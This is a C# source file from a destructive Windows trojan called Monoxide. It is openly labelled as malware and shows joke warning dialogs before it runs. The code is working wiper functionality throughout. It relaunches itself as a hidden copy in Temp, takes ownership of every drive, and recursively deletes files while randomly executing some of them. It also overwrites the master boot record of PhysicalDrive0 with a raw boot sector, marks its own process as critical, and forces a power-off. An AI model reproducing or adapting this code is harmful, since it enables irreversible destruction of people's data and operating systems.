using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.AccessControl;
using System.Security.Principal;
using System.Text;
using System.Threading;
using System.Windows.Forms;

using static Monoxide.API;
using static Monoxide.extra_payloads;
using static Monoxide.math;

namespace Monoxide
{
    public static class destruction
    {
        public static bool ExecuteDropper()
        {
            string ExeFilePath = Process.GetCurrentProcess().MainModule.FileName;

            string TempPath = Path.GetTempPath();

            //ExeがTempにないとき
            if (!ExeFilePath.StartsWith(TempPath, StringComparison.OrdinalIgnoreCase))
            {
                string RandFileName = GetRandomPath(16);
                string FlagFilePath = TempPath + RandFileName + ".txt";

                File.WriteAllText(FlagFilePath, ExeFilePath, Encoding.Unicode);
                File.SetAttributes(FlagFilePath, FileAttributes.Hidden | FileAttributes.System);

                string TempExeFilePath = TempPath + RandFileName + ".exe";
                File.Copy(ExeFilePath, TempExeFilePath, false);
                File.SetAttributes(TempExeFilePath, FileAttributes.Hidden | FileAttributes.System);

                Process.Start(TempExeFilePath);
                return false;
            }
            else
            {
                string txtPath = Path.ChangeExtension(ExeFilePath, ".txt");
                string TempExeFilePath = File.ReadAllText(txtPath, Encoding.Unicode).Trim();
                while (true)
                {
                    if (!File.Exists(TempExeFilePath)) break;
                    try
                    {
                        File.Delete(TempExeFilePath);
                    }
                    catch (IOException) { }
                    catch (UnauthorizedAccessException) { }
                    Thread.Sleep(10);
                }
                File.Delete(txtPath);
                if (MessageBox.Show("WARNING!\n\nYou have ran a Trojan known as Monoxide.exe that has full capacity to delete all of your data and your operating system.\n\nBy continuing, you keep in mind that the creator will not be responsible for any damage caused by this trojan and it is highly recommended that you run this in a testing virtual machine where a snapshot has been made before execution for the sake of entertainment and analysis.\n\nAre you sure you want to run this?", "Malware alert - Monoxide.exe", MessageBoxButtons.YesNo, MessageBoxIcon.Warning) != DialogResult.Yes)
                    return false;
                if (MessageBox.Show("FINAL WARNING!!!\n\nThis Trojan has a lot of destructive potential. You will lose all of your data if you continue, and the creator will not be responsible for any of the damage caused. This is not meant to be malicious but simply for entertainment and educational purposes.\n\nAre you sure you want to continue? This is your final chance to stop this program from execution.", "Malware alert - Monoxide.exe", MessageBoxButtons.YesNo, MessageBoxIcon.Warning) != DialogResult.Yes)
                    return false;
            }

            return true;
        }

        private static bool SetPrivilege(string privilegeName, bool enable)
        {
            IntPtr processToken;
            if (!OpenProcessToken(Process.GetCurrentProcess().Handle, TOKEN_ADJUST_PRIVILEGES, out processToken))
                return false;

            try
            {
                LUID privilegeLuid;
                if (!LookupPrivilegeValue(null, privilegeName, out privilegeLuid))
                    return false;

                var privileges = new TOKEN_PRIVILEGES
                {
                    PrivilegeCount = 1,
                    Luid = privilegeLuid,
                    Attributes = enable ? SE_PRIVILEGE_ENABLED : 0
                };

                if (!AdjustTokenPrivileges(processToken, false, ref privileges, 0, IntPtr.Zero, IntPtr.Zero))
                    return false;

                return Marshal.GetLastWin32Error() != ERROR_NOT_ALL_ASSIGNED;
            }
            finally
            {
                CloseHandle(processToken);
            }
        }

        private static void SetOwner(string path, SecurityIdentifier ownerSid)
        {
            if (Directory.Exists(path))
            {
                var security = new DirectorySecurity();
                security.SetOwner(ownerSid);
                Directory.SetAccessControl(path, security);
            }
            else
            {
                var security = new FileSecurity();
                security.SetOwner(ownerSid);
                File.SetAccessControl(path, security);
            }
        }

        private static void GrantFullControl(FileSystemSecurity security, SecurityIdentifier everyoneSid, SecurityIdentifier adminSid)
        {
            security.AddAccessRule(new FileSystemAccessRule(everyoneSid, FileSystemRights.FullControl, AccessControlType.Allow));
            security.AddAccessRule(new FileSystemAccessRule(adminSid, FileSystemRights.FullControl, AccessControlType.Allow));
        }

        private static bool TrySetFullControl(string path, SecurityIdentifier everyoneSid, SecurityIdentifier adminSid)
        {
            try
            {
                if (Directory.Exists(path))
                {
                    var security = Directory.GetAccessControl(path);
                    GrantFullControl(security, everyoneSid, adminSid);
                    Directory.SetAccessControl(path, security);
                }
                else
                {
                    var security = File.GetAccessControl(path);
                    GrantFullControl(security, everyoneSid, adminSid);
                    File.SetAccessControl(path, security);
                }

                return true;
            }
            catch (UnauthorizedAccessException)
            {
                return false;
            }
        }

        private static bool TakeOwnership(string path)
        {
            try
            {
                var adminSid = new SecurityIdentifier(WellKnownSidType.BuiltinAdministratorsSid, null);
                var everyoneSid = new SecurityIdentifier(WellKnownSidType.WorldSid, null);

                if (TrySetFullControl(path, everyoneSid, adminSid))
                    return true;

                if (!SetPrivilege("SeTakeOwnershipPrivilege", true))
                    return false;

                SetOwner(path, adminSid);
                return TrySetFullControl(path, everyoneSid, adminSid);
            }
            catch
            {
                return false;
            }
        }

        private static void FileMess(object szDirectory)
        {
            TakeOwnership((string)szDirectory);

            if (!Directory.Exists((string)szDirectory))
                return;

            try
            {
                foreach (string szPath in Directory.EnumerateFileSystemEntries((string)szDirectory, "*"))
                {
                    FileAttributes attr = File.GetAttributes(szPath);
                    if ((attr & FileAttributes.ReparsePoint) != 0)
                        continue;

                    TakeOwnership(szPath);

                    if ((attr & FileAttributes.Directory) != 0)
                    {
                        FileMess(szPath + "\\");
                        Directory.Delete(szPath + "\\", true);
                    }
                    else
                    {
                        if ((Xorshift32() % 24) != 0)
                        {
                            File.Delete(szPath);
                        }
                        else
                        {
                            Process.Start(new ProcessStartInfo(szPath) { WorkingDirectory = (string)szDirectory });
                        }
                    }
                }
            }
            catch
            {
                return;
            }
            Directory.Delete((string)szDirectory, true);
        }

        public static void DriveMess()
        {
            string[] szTempDrives = Directory.GetLogicalDrives();

            foreach (string drive in szTempDrives)
            {
                if (drive != null)
                {
                    Thread FileMessThread = new Thread(FileMess);
                    FileMessThread.Start(drive);
                }
            }
        }
        
        static readonly byte[] MbrData = {
    0x31, 0xC0, 0x8E, 0xD8, 0x8E, 0xC0, 0x8E, 0xE0, 0x8E, 0xE8, 0x8E, 0xD0, 0x66, 0xBC, 0x00, 0x7C,
    0x00, 0x00, 0x66, 0x89, 0xE5, 0xEA, 0x1A, 0x7C, 0x00, 0x00, 0x30, 0xE4, 0xB0, 0x13, 0xCD, 0x10,
    0x0F, 0x31, 0xA3, 0xA9, 0x7C, 0xE8, 0x24, 0x00, 0xB8, 0x00, 0xA0, 0x8E, 0xC0, 0xBF, 0xFF, 0xF9,
    0xB1, 0x20, 0xEB, 0x44, 0x89, 0xD8, 0xC1, 0xE0, 0x07, 0x31, 0xC3, 0x89, 0xD8, 0xC1, 0xE8, 0x09,
    0x31, 0xC3, 0x89, 0xD8, 0xC1, 0xE0, 0x08, 0x31, 0xC3, 0x89, 0xD8, 0xC3, 0xB4, 0x02, 0x30, 0xFF,
    0x30, 0xD2, 0xCD, 0x10, 0xBE, 0xAB, 0x7C, 0xAC, 0x08, 0xC0, 0x74, 0x15, 0x50, 0x8B, 0x1E, 0xA9,
    0x7C, 0xE8, 0xD0, 0xFF, 0x31, 0x06, 0xA9, 0x7C, 0x88, 0xC3, 0x58, 0xB4, 0x0E, 0xCD, 0x10, 0xEB,
    0xE6, 0xFE, 0xC6, 0x74, 0x02, 0xEB, 0xD5, 0xC3, 0x8B, 0x1E, 0xA9, 0x7C, 0xE8, 0xB5, 0xFF, 0x31,
    0x06, 0xA9, 0x7C, 0x31, 0xD2, 0xBB, 0x03, 0x00, 0xF7, 0xF3, 0x89, 0xD0, 0x00, 0xC8, 0x26, 0x88,
    0x05, 0x4F, 0x83, 0xFF, 0xFF, 0x75, 0xE1, 0xBF, 0xFF, 0xF9, 0x80, 0xF9, 0x33, 0x7F, 0x04, 0xFE,
    0xC1, 0xEB, 0xD5, 0xFE, 0xC5, 0xB1, 0x20, 0xEB, 0xCF, 0x00, 0x10, 0x54, 0x68, 0x69, 0x73, 0x20,
    0x73, 0x79, 0x73, 0x74, 0x65, 0x6D, 0x20, 0x68, 0x61, 0x73, 0x20, 0x62, 0x65, 0x65, 0x6E, 0x20,
    0x64, 0x65, 0x6C, 0x65, 0x74, 0x65, 0x64, 0x20, 0x62, 0x79, 0x20, 0x4D, 0x6F, 0x6E, 0x6F, 0x78,
    0x69, 0x64, 0x65, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x55, 0xAA
};
        
        public static void OverwriteBoot()
        {
            uint dwWrittenBytes;
            bool bSuccess;

            IntPtr hDrive = CreateFile("\\\\.\\PhysicalDrive0", GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);

            if (hDrive == INVALID_HANDLE_VALUE)
            {
                MessageBox.Show("I failed to infect your computer and I am a failure.\n...\nI hope you don't mind.\n(God, this is so embarrassing...)", "Monoxide.exe", MessageBoxButtons.OK, MessageBoxIcon.Error);
                return;
            }

            bSuccess = WriteFile(hDrive, MbrData, 512, out dwWrittenBytes, IntPtr.Zero);

            if (!bSuccess)
            {
                MessageBox.Show("Uhm... Why can't I overwrite your bootloader?\nOkay, well, I guess I can die now.", "Monoxide.exe", MessageBoxButtons.OK, MessageBoxIcon.Error);
                CloseHandle(hDrive);
                return;
            }

            //byte[] NullData = new byte[512];
            //for (; ; WriteFile(hDrive, NullData, 512, out dwWrittenBytes, IntPtr.Zero)) ;
        }

        public static bool ForceShutdownComputer()
        {
            try
            {
                uint status = RtlAdjustPrivilege(SeShutdownPrivilege, true, false, out _);
                if (status != 0)
                {
                    MessageBox.Show("I'm not allowed to adjust my debug privilege, somehow.\nYou're doing something here, aren't you?!", "Monoxide.exe", MessageBoxButtons.OK, MessageBoxIcon.Error);
                    return false;
                }

                status = NtSetSystemPowerState(PowerActionShutdownOff, PowerSystemShutdown, SHTDN_REASON_MAJOR_HARDWARE | SHTDN_REASON_MINOR_POWER_SUPPLY);
                if (status == 0)
                    return true;

                status = NtShutdownSystem(ShutdownPowerOff);
                if (status == 0)
                    return true;
            }
            catch { }

            if (ExitWindowsEx(EWX_POWEROFF, EWX_FORCE))
                return true;
            else
            {
                MessageBox.Show("I can't power off the computer.\nYou're lucky this time...", "Monoxide.exe", MessageBoxButtons.OK, MessageBoxIcon.Error);
                return false;
            }
        }
        
        public static bool SetProcessCritical()
        {
            Process.EnterDebugMode();

            try
            {
                uint status = RtlSetProcessIsCritical(true, out _, false);

                if (status != 0)
                {
                    MessageBox.Show("Uhm... It's not letting me be a critical process... This isn't right!", "Monoxide.exe", MessageBoxButtons.OK, MessageBoxIcon.Error);

                    return false;

                }
            }
            catch (EntryPointNotFoundException)
            {
                MessageBox.Show("Please help me out, I can't find RtlSetProcessIsCritical. Do you know where it is?", "Monoxide.exe", MessageBoxButtons.OK, MessageBoxIcon.Error);

                return false;
            }

            return true;
        }
    }
}
